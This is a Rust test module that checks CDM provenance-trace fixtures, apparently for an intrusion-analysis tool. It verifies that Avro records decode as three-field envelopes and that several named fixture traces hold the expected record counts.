    fn nullable(schema: &apache_avro::Schema) -> bool {
        matches!(schema, apache_avro::Schema::Union(u)
            if u.variants().iter().any(|v| matches!(v, apache_avro::Schema::Null)))
    }

    /// The defect this fixture exists for: a real record is a three-field
    /// `TCCDMDatum`, and an adapter that only understands a bare datum reads
    /// nothing at all from one.
    #[test]
    fn the_envelope_trace_decodes_to_real_three_field_envelopes() {
        let dir = std::env::temp_dir().join("aetia-fixtures-envelope");
        let _ = std::fs::remove_dir_all(&dir);
        let path = envelope_trace(&dir).expect("envelope trace");
        let records: Vec<Value> = aetia_cadets::RecordStream::open(&path, None)
            .expect("open")
            .map(|r| r.expect("record").1)
            .collect();
        assert_eq!(records.len(), 9);

        match &records[0] {
            Value::Record(fields) => {
                let keys: Vec<&str> = fields.iter().map(|(k, _)| k.as_str()).collect();
                assert_eq!(keys, vec!["datum", "CDMVersion", "source"]);
            }
            other => panic!("a record decodes to a record: {other:?}"),
        }

        let names: Vec<&str> = records
            .iter()
            .map(|r| {
                aetia_cadets::variant(r, aetia_cadets::CdmVersion::V18)
                    .unwrap_or_else(|| panic!("the envelope must resolve: {r:?}"))
                    .0
            })
            .collect();
        assert_eq!(
            names,
            vec![
                "NetFlowObject",
                "Subject",
                "Subject",
                "Subject",
                "FileObject",
                "Event",
                "Event",
                "Event",
                "Event"
            ]
        );
    }

    #[test]
    fn the_cdm_traces_are_readable_avro() {
        let dir = std::env::temp_dir().join("aetia-fixtures-cdm");
        let _ = std::fs::remove_dir_all(&dir);
        for (path, records) in [
            (wget_drop_trace(&dir).expect("wget-drop"), 9),
            (malformed_trace(&dir).expect("malformed"), 10),
            (severed_frontier_trace(&dir).expect("severed"), 6),
            (severed_frontier_trace_drop_last(&dir).expect("severed"), 6),
            (pipe_flow_trace(&dir).expect("pipe"), 8),
        ] {
            let n = aetia_cadets::RecordStream::open(&path, None)
                .expect("open")
                .count();
            assert_eq!(n, records, "{}", path.display());
        }
    }
}
